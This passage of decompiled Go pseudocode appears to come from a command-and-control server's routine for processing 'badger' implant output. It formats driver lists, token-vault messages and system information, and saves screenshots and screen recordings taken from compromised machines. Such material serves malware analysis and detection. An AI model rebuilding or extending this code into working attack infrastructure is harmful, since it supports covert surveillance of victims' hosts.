                      runtime.deferreturn(
                        (unsigned int)"[-] This host does not contain CLR required by your PE",
                        v3394._1,
                        1,
                        a4,
                        (_DWORD)k,
                        a6,
                        a7,
                        (_DWORD)a8,
                        a9);
                      result._1 = v2354._1;
                      result._0 = v2354._0;
                      return result;
                    }
                  }
                }
                goto LABEL_1046;
              }
              v1890 = v3394._1;
              v1923 = ii;
              v2185 = v3394._0;
              v182 = *(_QWORD *)(v3394._0 + 24LL);
              v183 = *(_BYTE **)(v3394._0 + 16LL);
              if ( v182 == 1 )
              {
                if ( *v183 == 52 )
                {
                  v2473 = runtime.concatstring2(0, 0, 0, "[*] Using Dotnet v4.0.30319:\n\n", 30);
                  v1751 = v2473._0;
                  v1752 = v2473._1;
                  goto LABEL_218;
                }
                if ( *v183 == 50 )
                {
                  v2472 = runtime.concatstring2(0, 0, 0, "[*] Using Dotnet v2.0.50727:\n\n", 30);
                  v1751 = v2472._0;
                  v1752 = v2472._1;
LABEL_218:
                  v2020 = v1752;
                  v2272 = v1751;
                  v2475 = strings.Join(v2185 + (((2 - v1923) >> 63) & 0x20uLL), v1890 - 2, v1923 - 2, unk_90EFF0, 1);
                  v2354 = runtime.concatstring2(0, v2272, v2020, v2475._0, v2475._1);
                  runtime.deferreturn(v2354._0, v2354._1, v184, v185, v186, v187, v188, v189, v190);
                  result._1 = v2354._1;
                  result._0 = v2354._0;
                  return result;
                }
              }
              v2474 = runtime.concatstring4(0, 0, 0, "[*] Using Dotnet ", 17, v183, v182, &unk_84C186, 3);
              v1751 = v2474._0;
              v1752 = v2474._1;
              goto LABEL_218;
            case 17601LL:
              if ( a7 <= 1 )
              {
                v2354._0 = "[-] No drivers found";
                v2354._1 = 20;
                runtime.deferreturn(
                  (unsigned int)"[-] No drivers found",
                  a2,
                  17601,
                  a4,
                  (_DWORD)k,
                  a6,
                  a7,
                  (_DWORD)a8,
                  a9);
                result._1 = v2354._1;
                result._0 = v2354._0;
                return result;
              }
              v3395 = strings.Split(a6, a7, unk_90EFF0, 1);
              if ( v3395._1 == 0 )
                runtime.panicIndex(0, 0, 0);
              v1915 = (_BYTE *)v3395._1;
              v2222 = v3395._0;
              v1930 = v173;
              v2471 = runtime.concatstring3(
                        0,
                        "[*] ",
                        4,
                        *(_QWORD *)v3395._0,
                        *(_QWORD *)(v3395._0 + 8LL),
                        " Drivers found:\n\n",
                        17);
              v1744 = (const char *)v2471._0;
              a2 = v2471._1;
              v174 = v2222 + (((1 - v1930) >> 63) & 0x10);
              v2222 = v174;
              a8 = --v1915;
              ii = 0;
              while ( ii < (__int64)a8 )
              {
                v2042 = a2;
                v2294 = v1744;
                v1979 = ii;
                v3396 = strings.Split(*(_QWORD *)(16 * ii + v174), *(_QWORD *)(16 * ii + v174 + 8), &unk_84BFBA, 1);
                if ( (__int64)v3396._1 >= 4 )
                {
                  v2234 = (_QWORD *)v3396._0;
                  v2358 = 0;
                  *(_QWORD *)&v2357 = &RTYPE_string;
                  *((_QWORD *)&v2357 + 1) = &off_911010;
                  v1558 = runtime.convTstring(*(_QWORD *)v3396._0, *(_QWORD *)(v3396._0 + 8LL));
                  *(_QWORD *)&v2358 = &RTYPE_string;
                  *((_QWORD *)&v2358 + 1) = v1558;
                  v3146 = fmt.Sprintf("[+] %-18s: %s\n", 14, &v2357, 2, 2);
                  v3147 = runtime.concatstring2(0, v2294, v2042, v3146._0, v3146._1);
                  v2294 = (const char *)v3147._0;
                  v2042 = v3147._1;
                  v2358 = 0;
                  *(_QWORD *)&v2357 = &RTYPE_string;
                  *((_QWORD *)&v2357 + 1) = &sModuleName;
                  v1559 = runtime.convTstring(v2234[2], v2234[3]);
                  *(_QWORD *)&v2358 = &RTYPE_string;
                  *((_QWORD *)&v2358 + 1) = v1559;
                  v3148 = fmt.Sprintf("  - %-18s: %s\n", 14, &v2357, 2, 2);
                  v3149 = runtime.concatstring2(0, v2294, v2042, v3148._0, v3148._1);
                  v2294 = (const char *)v3149._0;
                  v2042 = v3149._1;
                  v2358 = 0;
                  *(_QWORD *)&v2357 = &RTYPE_string;
                  *((_QWORD *)&v2357 + 1) = &sCompanyName;
                  v1560 = runtime.convTstring(v2234[4], v2234[5]);
                  *(_QWORD *)&v2358 = &RTYPE_string;
                  *((_QWORD *)&v2358 + 1) = v1560;
                  v3150 = fmt.Sprintf("  - %-18s: %s\n", 14, &v2357, 2, 2);
                  v3151 = runtime.concatstring2(0, v2294, v2042, v3150._0, v3150._1);
                  v2294 = (const char *)v3151._0;
                  v2042 = v3151._1;
                  v2358 = 0;
                  *(_QWORD *)&v2357 = &RTYPE_string;
                  *((_QWORD *)&v2357 + 1) = &sDescription_0;
                  v1561 = runtime.convTstring(v2234[6], v2234[7]);
                  *(_QWORD *)&v2358 = &RTYPE_string;
                  *((_QWORD *)&v2358 + 1) = v1561;
                  v3152 = fmt.Sprintf("  - %-18s: %s\n\n", 15, &v2357, 2, 2);
                  v3153 = runtime.concatstring2(0, v2294, v2042, v3152._0, v3152._1);
                  v1744 = (const char *)v3153._0;
                  a2 = v3153._1;
                }
                else
                {
                  a2 = v2042;
                  v1744 = v2294;
                }
                ii = v1979 + 1;
                v174 = v2222;
                a8 = v1915;
              }
              goto LABEL_1277;
            case 18123LL:
              if ( a7 > 1 )
              {
                v2354 = runtime.concatstring3(0, "[*] Token removed from Token Vault: '", 37, a6, a7, &unk_910A60, 1);
                runtime.deferreturn(v2354._0, v2354._1, v175, v176, v177, v178, v179, v180, v181);
                result._1 = v2354._1;
                result._0 = v2354._0;
                return result;
              }
              goto LABEL_1046;
            default:
              goto LABEL_1032;
          }
        }
        if ( ii == 16527 )
        {
          if ( a7 > 1 )
          {
            v2354 = runtime.concatstring2(0, "[*] Directory removed: ", 23, a6, a7);
            runtime.deferreturn(v2354._0, v2354._1, v192, v193, v194, v195, v196, v197, v198);
            result._1 = v2354._1;
            result._0 = v2354._0;
            return result;
          }
          goto LABEL_1046;
        }
        v2387 = a1;
        v2389 = a2;
        if ( ii == 16796 )
        {
          if ( a7 <= 1 )
            goto LABEL_1032;
          v3473 = (time.Time)time.Now(a1);
          v2414.str = (uint8 *)"01-02-2006 15-04-05";
          v2414.len = 19;
          v2476 = time.Time.Format(v3473, v2414);
          v2477 = runtime.concatstring2(v2096, v2476.str, v2476.len, ".png", 4);
          v3393 = strings.ReplaceAll(v2477._0, v2477._1, &unk_910A68, 1, &unk_90F028, 1);
          v2478 = runtime.concatstring5(
                    (unsigned int)&v2095,
                    (_DWORD)v2392,
                    v2394,
                    (unsigned int)&unk_90F028,
                    1,
                    v2387,
                    v2389,
                    (unsigned int)&unk_90F028,
                    1,
                    v3393._0,
                    v3393._1);
          v2149 = v2478._0;
          v1865 = v2478._1;
          v3460 = `encoding/base64.(*Encoding).DecodeString`(qword_B59300, v2396, v2398);
          LODWORD(a1) = v3460._0;
          LODWORD(a2) = v3460._1;
          LODWORD(ii) = v3460._2;
          LODWORD(a4) = v3460._3;
          if ( v3460._3 != 0 )
            goto LABEL_1032;
          v2053 = v3460._1;
          v2308.array = (uint8 *)v3460._0;
          v2054 = v3460._2;
          v2479 = runtime.concatstring2(0, "downloads/", 10, v2149, v1865);
          v2308.len = v2479._0;
          v2055 = v2479._1;
          v3461 = os.Stat("downloads/", 10);
          if ( (unsigned __int8)os.IsNotExist(v3461._2, v3461._3) != 0
            && (v199 = os.MkdirAll("downloads/", 10, 511)) != 0 )
          {
            v2355 = 0;
            *(_QWORD *)&v2355 = *(_QWORD *)(v199 + 8);
            *((_QWORD *)&v2355 + 1) = v200;
            v2480 = fmt.Sprintf("Error writing to downloads directory: %v", 40, &v2355, 1, 1);
            v2086 = v2480._1;
            str = (uint8 *)v2480._0;
            v2400 = (`struct { F uintptr; .autotmp_607 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_589 string }`);
            v2400->.F = (uintptr)main.process_badger_output.func1;
            v2400->.autotmp_607.len = v2086;
            if ( dword_B89DB0 == 0 )
            {
              v201 = str;
LABEL_282:
              v2400->.autotmp_607.str = v201;
              v246 = runtime.newproc(v2400);
              v2354._0 = "ignore";
              v2354._1 = 6;
              runtime.deferreturn(v246, v247, (unsigned int)"ignore", v248, v249, v250, v251, v252, v253);
              result._1 = v2354._1;
              result._0 = v2354._0;
              return result;
            }
          }
          else
          {
            v2481 = os.OpenFile(v2308.len, v2055, 1090, 511);
            v2052 = v2481._1;
            v2307 = v208;
            if ( v2481._1 != 0 )
            {
              v2357 = 0;
              v2358 = 0;
              v209 = runtime.convTstring(v2308.len, v2055);
              *(_QWORD *)&v2357 = &RTYPE_string;
              *((_QWORD *)&v2357 + 1) = v209;
              if ( v2052 != 0 )
                v210 = *(_QWORD *)(v2052 + 8);
              else
                v210 = 0;
              *(_QWORD *)&v2358 = v210;
              *((_QWORD *)&v2358 + 1) = v2307;
              v2482 = fmt.Sprintf("Error writing file %s: %v", 25, &v2357, 2, 2);
              v2086 = v2482._1;
              str = (uint8 *)v2482._0;
              v2400 = (`struct { F uintptr; .autotmp_607 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_590 string }`);
              v2400->.F = (uintptr)main.process_badger_output.func2;
              v2400->.autotmp_607.len = v2086;
              if ( dword_B89DB0 == 0 )
              {
                v201 = str;
                goto LABEL_282;
              }
            }
            else
            {
              v2301 = (`*os.File`)v2481._0;
              v2356[0] = main.process_badger_output.func3;
              v2356[1] = v2481._0;
              v2098 = v2356;
              v211 = runtime.deferprocStack(
                       (unsigned int)&v2097,
                       0,
                       (unsigned int)v2356,
                       v202,
                       v203,
                       v204,
                       v205,
                       v206,
                       v207);
              if ( v211 != 0 )
              {
                runtime.deferreturn(v211, v213, v212, v214, v215, v216, v217, v218, v219);
                result._1 = v2354._1;
                result._0 = v2354._0;
                return result;
              }
              v3479.array = v2308.array;
              v3479.len = v2053;
              v3479.cap = v2054;
              if ( `os.(*File).Write`(v2301, v3479)._1.tab == nullptr )
              {
                main.broadcast_downloads(0);
                v2354 = runtime.concatstring2(0, "[*] Screenshot saved to downloads: ", 35, v2149, v1865);
                runtime.deferreturn(v2354._0, v2354._1, v222, v223, v224, v225, v226, v227, v228);
                result._1 = v2354._1;
                result._0 = v2354._0;
                return result;
              }
              v2357 = 0;
              v2358 = 0;
              v220 = runtime.convTstring(v2308.len, v2055);
              *(_QWORD *)&v2357 = &RTYPE_string;
              *((_QWORD *)&v2357 + 1) = v220;
              if ( v2052 != 0 )
                v221 = *(_QWORD *)(v2052 + 8);
              else
                v221 = 0;
              *(_QWORD *)&v2358 = v221;
              *((_QWORD *)&v2358 + 1) = v2307;
              v2483 = fmt.Sprintf("Error writing file %s: %v", 25, &v2357, 2, 2);
              v2086 = v2483._1;
              str = (uint8 *)v2483._0;
              v2400 = (`struct { F uintptr; .autotmp_607 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_592 string }`);
              v2400->.F = (uintptr)main.process_badger_output.func4;
              v2400->.autotmp_607.len = v2086;
              if ( dword_B89DB0 == 0 )
              {
                v201 = str;
                goto LABEL_282;
              }
            }
          }
        }
        else
        {
          if ( ii != 16797 )
            goto LABEL_1032;
          if ( a7 == 0 )
            goto LABEL_1046;
          v3391 = strings.Split(a6, a7, &unk_910A68, 1);
          LODWORD(a2) = v3391._1;
          if ( v3391._1 != 4 || *(_QWORD *)(v3391._0 + 8LL) != 2 || **(_WORD **)v3391._0 != 16705 )
          {
            if ( v3391._1 != 3 )
              goto LABEL_1046;
            v254 = *(_WORD **)v3391._0;
            a8 = *(_BYTE **)(v3391._0 + 8LL);
            if ( a8 != (_BYTE *)&unk_2 || *v254 != 16961 )
            {
              if ( a8 != (_BYTE *)&unk_2 || *v254 != 17217 )
                goto LABEL_1046;
              v266 = *(_QWORD *)(v3391._0 + 24LL);
              v267 = *(_QWORD *)(v3391._0 + 16LL);
              v1851 = *(_QWORD *)(v3391._0 + 40LL);
              v2131 = *(_QWORD *)(v3391._0 + 32LL);
              v2496 = strconv.ParseInt(v267, v266, 10, 64);
              if ( v2496._1 != 0 )
              {
                v268 = 26;
                v269 = "[+] Recording started at: ";
              }
              else
              {
                v3477 = (time.Time)time.Unix(v2496._0, 0);
                v2497 = time.Time.String(v3477);
                v2498 = runtime.concatstring3(
                          0,
                          "[+] Recording started at: ",
                          26,
                          v2497.str,
                          v2497.len,
                          "\n[+] Recording will stop at: ",
                          29);
                v269 = (const char *)v2498._0;
                v268 = v2498._1;
              }
              v2001 = v268;
              v2253 = v269;
              v2499 = strconv.ParseInt(v2131, v1851, 10, 64);
              if ( v2499._1 != 0 )
              {
                a2 = v2001;
                v1744 = v2253;
              }
              else
              {
                v3478 = (time.Time)time.Unix(v2499._0, 0);
                v2500 = time.Time.String(v3478);
                v2501 = runtime.concatstring2(0, v2253, v2001, v2500.str, v2500.len);
                v1744 = (const char *)v2501._0;
                a2 = v2501._1;
              }
              goto LABEL_1277;
            }
            v2492 = runtime.concatstring3(
                      0,
                      "/tmp/-Wall",
                      5,
                      *(_QWORD *)(v3391._0 + 16LL),
                      *(_QWORD *)(v3391._0 + 24LL),
                      L"/",
                      1);
            v2240 = v2492._0;
            v1946 = v2492._1;
            v3474 = (time.Time)time.Now(v2492._0);
            v2415.str = (uint8 *)"01-02-2006 15-04-05";
            v2415.len = 19;
            v2493 = time.Time.Format(v3474, v2415);
            v3392 = strings.ReplaceAll(v2493.str, v2493.len, &unk_910A68, 1, &unk_90F028, 1);
            v2494 = runtime.concatstring5(
                      (unsigned int)&v2087,
                      (_DWORD)v2392,
                      v2394,
                      (unsigned int)&unk_90F028,
                      1,
                      v2387,
                      v2389,
                      (unsigned int)&unk_90F028,
                      1,
                      v3392._0,
                      v3392._1);
            v2495 = runtime.concatstring3(0, "downloads/", 10, v2494._0, v2494._1, "-recording.avi", 14);
            v2151 = v2495._0;
            v1866 = v2495._1;
            v3464 = main.jpegNew(v2495._0, v2495._1, 0x780u, 0x438u, 8);
            if ( v3464._2 != 0 )
            {
              v2355 = 0;
              *(_QWORD *)&v2355 = *(_QWORD *)(v3464._2 + 8LL);
              *((_QWORD *)&v2355 + 1) = v3464._3;
              v2354 = fmt.Sprintf("[-] Codec error 1: %v", 21, &v2355, 1, 1);
              runtime.deferreturn(v2354._0, v2354._1, v255, v256, v257, v258, v259, v260, v261);
              result._1 = v2354._1;
              result._0 = v2354._0;
              return result;
            }
            v2075 = v3464._0;
            v2338 = v3464._1;
            v262 = 0;
            v263 = 0;
            v264 = 0;
            v265 = 0;
            while ( 1 )
            {
              v1949 = v263;
              v1948 = v265;
              v2242 = (_QWORD *)v264;
              v2000 = v262;
              v2355 = 0;
              v1525 = runtime.convT64(v262);
              *(_QWORD *)&v2355 = &RTYPE_int;
              *((_QWORD *)&v2355 + 1) = v1525;
              v3143 = fmt.Sprintf("%d.jpg", 6, &v2355, 1, 1);
              v2243 = (void *)v3143._0;
              v1984 = v3143._1;
              v3144 = runtime.concatstring2(0, v2240, v1946, v3143._0, v3143._1);
              v3468 = os.Stat(v3144._0, v3144._1);
              v1784 = v3468._2;
              v1785 = v3468._3;
              if ( v3468._2 != 0 )
                break;
              v1526 = v1948 + 1;
              v1527 = v1949;
              if ( v1949 < v1948 + 1 )
                v1528 = runtime.growslice(1, &RTYPE_string);
              else
                v1528 = (__int64)v2242;
              v1529 = 16 * (v1526 - 1);
              *(_QWORD *)(v1528 + v1529 + 8) = v1984;
              if ( dword_B89DB0 != 0 )
              {
                v1531 = runtime.gcWriteBarrier2();
                v1530 = v2243;
                *v1531 = v2243;
                v1531[1] = *(void **)(v1528 + v1529);
              }
              else
              {
                v1530 = v2243;
              }
              *(_QWORD *)(v1528 + v1529) = v1530;
              v263 = v1527;
              v264 = v1528;
              v265 = v1526;
              v262 = v2000 + 1;
            }
            v1532 = v2242;
            for ( j = 0; j < v1948; j = v2086 + 1 )
            {
              v2086 = j;
              v2350 = (__int64)v1532;
              v3145 = runtime.concatstring2(0, v2240, v1946, *v1532, v1532[1]);
              File = `io/ioutil.ReadFile`(v3145._0, v3145._1);
              if ( File._3 != 0 )
              {
                v2355 = 0;
                *(_QWORD *)&v1534 = *(_QWORD *)(File._3 + 8LL);
                v2355 = v1534;
                v2354 = fmt.Sprintf("[-] Codec error 2: %v", 21, &v2355, 1, 1);
                runtime.deferreturn(v2354._0, v2354._1, v1544, v1545, v1546, v1547, v1548, v1549, v1550);
                result._1 = v2354._1;
                result._0 = v2354._0;
                return result;
              }
              v1535 = (*(__int64 (__golang **)(__int64, _QWORD, _QWORD, _QWORD))(v2075 + 24))(
                        v2338,
                        File._0,
                        File._1,
                        File._2);
              if ( v1535 != 0 )
              {
                v2355 = 0;
                *(_QWORD *)&v2355 = *(_QWORD *)(v1535 + 8);
                *((_QWORD *)&v2355 + 1) = v1536;
                v2354 = fmt.Sprintf("[-] Codec error 3: %v", 21, &v2355, 1, 1);
                runtime.deferreturn(v2354._0, v2354._1, v1537, v1538, v1539, v1540, v1541, v1542, v1543);
                result._1 = v2354._1;
                result._0 = v2354._0;
                return result;
              }
              v1532 = (_QWORD *)(v2350 + 16);
            }
            os.RemoveAll(v2240, v1946, v1784, v1785);
            main.broadcast_downloads(0);
            v2354 = runtime.concatstring2(0, "[+] Recording saved to downloads: ", 34, v2151, v1866);
            runtime.deferreturn(v2354._0, v2354._1, v1551, v1552, v1553, v1554, v1555, v1556, v1557);
            result._1 = v2354._1;
            result._0 = v2354._0;
            return result;
          }
          v2161 = (_QWORD *)v3391._0;
          v2484 = runtime.concatstring2(0, "/tmp/-Wall", 5, *(_QWORD *)(v3391._0 + 16LL), *(_QWORD *)(v3391._0 + 24LL));
          v2241 = v2484._0;
          v1947 = v2484._1;
          v2485 = runtime.concatstring4(0, v2484._0, v2484._1, L"/", 1, v2161[4], v2161[5], ".jpg", 4);
          v2251 = v2485._0;
          v1997 = v2485._1;
          v3462 = `encoding/base64.(*Encoding).DecodeString`(qword_B59300, v2161[6], v2161[7]);
          if ( v3462._3 != 0 )
          {
            v2355 = 0;
            *(_QWORD *)&v229 = *(_QWORD *)(v3462._3 + 8LL);
            v2355 = v229;
            v2486 = fmt.Sprintf("Error decoding frame: %v", 24, &v2355, 1, 1);
            v2086 = v2486._1;
            str = (uint8 *)v2486._0;
            v2400 = (`struct { F uintptr; .autotmp_607 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_606 string }`);
            v2400->.F = (uintptr)main.process_badger_output.func17;
            v2400->.autotmp_607.len = v2086;
            if ( dword_B89DB0 == 0 )
            {
              v201 = str;
              goto LABEL_282;
            }
          }
          else
          {
            v2252 = v3462._0;
            v1998 = v3462._1;
            v1999 = v3462._2;
            v3463 = os.Stat(v2241, v1947);
            if ( (unsigned __int8)os.IsNotExist(v3463._2, v3463._3) != 0 && (v230 = os.MkdirAll(v2241, v1947, 511)) != 0 )
            {
              v2306 = v231;
              v2051 = v230;
              v2357 = 0;
              v2358 = 0;
              v243 = runtime.convTstring(v2241, v1947);
              *(_QWORD *)&v2357 = &RTYPE_string;
              *((_QWORD *)&v2357 + 1) = v243;
              if ( v2051 != 0 )
                v244 = *(_QWORD *)(v2051 + 8);
              else
                v244 = 0;
              *(_QWORD *)&v2358 = v244;
              *((_QWORD *)&v2358 + 1) = v2306;
              v2491 = fmt.Sprintf("Error creating directory: %s, %v", 32, &v2357, 2, 2);
              v2086 = v2491._1;
              str = (uint8 *)v2491._0;
              v2400 = (`struct { F uintptr; .autotmp_607 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_607 string }`);
              v2400->.F = (uintptr)main.process_badger_output.func18;
              v2400->.autotmp_607.len = v2086;
              if ( dword_B89DB0 == 0 )
              {
                v201 = str;
                goto LABEL_282;
              }
            }
            else
            {
              v2487 = os.OpenFile(v2251, v1997, 1090, 420);
              if ( v2487._1 == 0 )
              {
                v2298 = (`*os.File`)v2487._0;
                v233 = `io/ioutil.WriteFile`(v2251, v1997, v2252, v1998, v1999, 420);
                if ( v233 == 0 )
                {
                  LODWORD(a2) = `os.(*File).Close`(v2298).data;
                  goto LABEL_1046;
                }
                v2355 = 0;
                *(_QWORD *)&v2355 = *(_QWORD *)(v233 + 8);
                *((_QWORD *)&v2355 + 1) = v234;
                v2489 = fmt.Sprintf("Error writing frame: %v", 23, &v2355, 1, 1);
                v2086 = v2489._1;
                str = (uint8 *)v2489._0;
                v2401 = (`struct { F uintptr; .autotmp_609 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_609 string }`);
                v2401->.F = (uintptr)main.process_badger_output.func20;
                v2401->.autotmp_609.len = v2086;
                if ( dword_B89DB0 != 0 )
                {
                  v236 = runtime.gcWriteBarrier1();
                  v235 = str;
                  *v236 = str;
                }
                else
                {
                  v235 = str;
                }
                v2401->.autotmp_609.str = v235;
                runtime.newproc(v2401);
                v2490 = `os.(*File).Close`(v2298);
                v2354._0 = "ignore";
                v2354._1 = 6;
                runtime.deferreturn(v2490.tab, v2490.data, (unsigned int)"ignore", v237, v238, v239, v240, v241, v242);
                result._1 = v2354._1;
                result._0 = v2354._0;
                return result;
              }
              v2355 = 0;
              *(_QWORD *)&v2355 = *(_QWORD *)(v2487._1 + 8LL);
              *((_QWORD *)&v2355 + 1) = v232;
              v2488 = fmt.Sprintf("Error creating file in /tmp/: %v", 32, &v2355, 1, 1);
              v2086 = v2488._1;
              str = (uint8 *)v2488._0;
              v2400 = (`struct { F uintptr; .autotmp_607 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_608 string }`);
              v2400->.F = (uintptr)main.process_badger_output.func19;
              v2400->.autotmp_607.len = v2086;
              if ( dword_B89DB0 == 0 )
              {
                v201 = str;
                goto LABEL_282;
              }
            }
          }
        }
        v245 = runtime.gcWriteBarrier1();
        v201 = str;
        *v245 = str;
        goto LABEL_282;
      }
      switch ( ii )
      {
        case 18514LL:
          if ( a7 <= 1 )
            goto LABEL_1046;
          v3387 = strings.Split(a6, a7, &unk_910A68, 1);
          if ( v3387._1 == 15 )
          {
            v2214 = (_QWORD *)v3387._0;
            v2358 = 0;
            *(_QWORD *)&v2357 = &RTYPE_string;
            *((_QWORD *)&v2357 + 1) = &sMemoryUsed;
            v2507 = runtime.concatstring2(0, *(_QWORD *)v3387._0, *(_QWORD *)(v3387._0 + 8LL), &unk_84C183, 3);
            v282 = runtime.convTstring(v2507._0, v2507._1);
            *(_QWORD *)&v2358 = &RTYPE_string;
            *((_QWORD *)&v2358 + 1) = v282;
            v2508 = fmt.Sprintf("  - %-30s: %s\n", 14, &v2357, 2, 2);
            v2509 = runtime.concatstring2(0, "[*] System Info:\n\n", 18, v2508._0, v2508._1);
            v2287 = v2509._0;
            v2035 = v2509._1;
            v2358 = 0;
            *(_QWORD *)&v2357 = &RTYPE_string;
            *((_QWORD *)&v2357 + 1) = &sFreeSpaceC;
            v2510 = runtime.concatstring2(0, v2214[2], v2214[3], &unk_84C183, 3);
            v283 = runtime.convTstring(v2510._0, v2510._1);
            *(_QWORD *)&v2358 = &RTYPE_string;
            *((_QWORD *)&v2358 + 1) = v283;
            v2511 = fmt.Sprintf("  - %-30s: %s\n", 14, &v2357, 2, 2);
            v2512 = runtime.concatstring2(0, v2287, v2035, v2511._0, v2511._1);
            v2287 = v2512._0;
            v2035 = v2512._1;
            v2358 = 0;
            *(_QWORD *)&v2357 = &RTYPE_string;
            *((_QWORD *)&v2357 + 1) = &sTotalSpaceC;
            v2513 = runtime.concatstring2(0, v2214[4], v2214[5], &unk_84C183, 3);
            v284 = runtime.convTstring(v2513._0, v2513._1);
            *(_QWORD *)&v2358 = &RTYPE_string;
            *((_QWORD *)&v2358 + 1) = v284;
            v2514 = fmt.Sprintf("  - %-30s: %s\n", 14, &v2357, 2, 2);
            v2515 = runtime.concatstring2(0, v2287, v2035, v2514._0, v2514._1);
            v1754 = v2515._0;
            v1755 = v2515._1;
            v285 = v2214;
            if ( v2214[7] == 1 )
            {
              v2086 = v2515._1;
              str = (uint8 *)v2515._0;
              v286 = (_BYTE *)v2214[6];
              if ( *v286 == 57 )
              {
                *(_QWORD *)&v2357 = &RTYPE_string;
                *((_QWORD *)&v2357 + 1) = &off_911340;
                *(_QWORD *)&v2358 = &RTYPE_string;
                *((_QWORD *)&v2358 + 1) = &off_910F40;
                v2518 = fmt.Sprintf("  - %-30s: %s\n", 14, &v2357, 2, 2);
                v2519 = runtime.concatstring2(0, str, v2086, v2518._0, v2518._1);
                v1754 = v2519._0;
                v1755 = v2519._1;
                v285 = v2214;
              }
              else if ( *v286 == 48 )
              {
                *(_QWORD *)&v2357 = &RTYPE_string;
                *((_QWORD *)&v2357 + 1) = &off_911340;
                *(_QWORD *)&v2358 = &RTYPE_string;
                *((_QWORD *)&v2358 + 1) = &off_910F30;
                v2516 = fmt.Sprintf("  - %-30s: %s\n", 14, &v2357, 2, 2);
                v2517 = runtime.concatstring2(0, str, v2086, v2516._0, v2516._1);
                v1754 = v2517._0;
                v1755 = v2517._1;
                v285 = v2214;
              }
            }
            v2035 = v1755;
            v2287 = v1754;
            v2358 = 0;
            *(_QWORD *)&v2357 = &RTYPE_string;
            *((_QWORD *)&v2357 + 1) = &sActiveProcesso;
            v287 = runtime.convTstring(v285[8], v285[9]);
            *(_QWORD *)&v2358 = &RTYPE_string;
            *((_QWORD *)&v2358 + 1) = v287;
            v2520 = fmt.Sprintf("  - %-30s: %s\n", 14, &v2357, 2, 2);
            v2521 = runtime.concatstring2(0, v2287, v2035, v2520._0, v2520._1);
            v2287 = v2521._0;
            v2035 = v2521._1;
            v2358 = 0;
            *(_QWORD *)&v2357 = &RTYPE_string;
            *((_QWORD *)&v2357 + 1) = &sAllocationGran;
            v288 = runtime.convTstring(v2214[10], v2214[11]);
            *(_QWORD *)&v2358 = &RTYPE_string;
            *((_QWORD *)&v2358 + 1) = v288;
            v2522 = fmt.Sprintf("  - %-30s: %s\n", 14, &v2357, 2, 2);
            v2523 = runtime.concatstring2(0, v2287, v2035, v2522._0, v2522._1);
            v2287 = v2523._0;
            v2035 = v2523._1;
            v2358 = 0;
            *(_QWORD *)&v2357 = &RTYPE_string;
            *((_QWORD *)&v2357 + 1) = &sNumberOfProces;
            v289 = runtime.convTstring(v2214[12], v2214[13]);
            *(_QWORD *)&v2358 = &RTYPE_string;
            *((_QWORD *)&v2358 + 1) = v289;
            v2524 = fmt.Sprintf("  - %-30s: %s\n", 14, &v2357, 2, 2);
            v2525 = runtime.concatstring2(0, v2287, v2035, v2524._0, v2524._1);
            v2287 = v2525._0;
            v2035 = v2525._1;
            v2358 = 0;
            *(_QWORD *)&v2357 = &RTYPE_string;
            *((_QWORD *)&v2357 + 1) = &off_911380;
            v290 = runtime.convTstring(v2214[14], v2214[15]);
            *(_QWORD *)&v2358 = &RTYPE_string;
            *((_QWORD *)&v2358 + 1) = v290;
            v2526 = fmt.Sprintf("  - %-30s: %s\n", 14, &v2357, 2, 2);
            v2527 = runtime.concatstring2(0, v2287, v2035, v2526._0, v2526._1);
            v2287 = v2527._0;
            v2035 = v2527._1;
            v2358 = 0;
            *(_QWORD *)&v2357 = &RTYPE_string;
            *((_QWORD *)&v2357 + 1) = &off_911390;
            v291 = runtime.convTstring(v2214[16], v2214[17]);
            *(_QWORD *)&v2358 = &RTYPE_string;
            *((_QWORD *)&v2358 + 1) = v291;
            v2528 = fmt.Sprintf("  - %-30s: %s\n", 14, &v2357, 2, 2);
            v2529 = runtime.concatstring2(0, v2287, v2035, v2528._0, v2528._1);
            v2287 = v2529._0;
            v2035 = v2529._1;
            v2358 = 0;
            *(_QWORD *)&v2357 = &RTYPE_string;
            *((_QWORD *)&v2357 + 1) = &sProcessorType;
            v2530 = runtime.concatstring2(0, &unk_90F048, 1, v2214[18], v2214[19]);
            v292 = runtime.convTstring(v2530._0, v2530._1);
            *(_QWORD *)&v2358 = &RTYPE_string;
            *((_QWORD *)&v2358 + 1) = v292;
            v2531 = fmt.Sprintf("  - %-30s: %s\n", 14, &v2357, 2, 2);
            v2532 = runtime.concatstring2(0, v2287, v2035, v2531._0, v2531._1);
            v2287 = v2532._0;
            v2035 = v2532._1;
            v2358 = 0;
            *(_QWORD *)&v2357 = &RTYPE_string;
            *((_QWORD *)&v2357 + 1) = &sMaximumApplica;
            v293 = runtime.convTstring(v2214[20], v2214[21]);
            *(_QWORD *)&v2358 = &RTYPE_string;
            *((_QWORD *)&v2358 + 1) = v293;
            v2533 = fmt.Sprintf("  - %-30s: %s\n", 14, &v2357, 2, 2);
            v2534 = runtime.concatstring2(0, v2287, v2035, v2533._0, v2533._1);
            v2287 = v2534._0;
            v2035 = v2534._1;
            v2358 = 0;
            *(_QWORD *)&v2357 = &RTYPE_string;
            *((_QWORD *)&v2357 + 1) = &sMinimumApplica;
            v294 = runtime.convTstring(v2214[22], v2214[23]);
            *(_QWORD *)&v2358 = &RTYPE_string;
            *((_QWORD *)&v2358 + 1) = v294;
            v2535 = fmt.Sprintf("  - %-30s: %s\n", 14, &v2357, 2, 2);
            v2536 = runtime.concatstring2(0, v2287, v2035, v2535._0, v2535._1);
            v2287 = v2536._0;
            v2035 = v2536._1;
            v2358 = 0;
            *(_QWORD *)&v2357 = &RTYPE_string;
            *((_QWORD *)&v2357 + 1) = &sProcessorLevel;
            v295 = runtime.convTstring(v2214[24], v2214[25]);
            *(_QWORD *)&v2358 = &RTYPE_string;
            *((_QWORD *)&v2358 + 1) = v295;
            v2537 = fmt.Sprintf("  - %-30s: %s\n", 14, &v2357, 2, 2);
            v2538 = runtime.concatstring2(0, v2287, v2035, v2537._0, v2537._1);
            v2287 = v2538._0;
            v2035 = v2538._1;
            v2358 = 0;
            *(_QWORD *)&v2357 = &RTYPE_string;
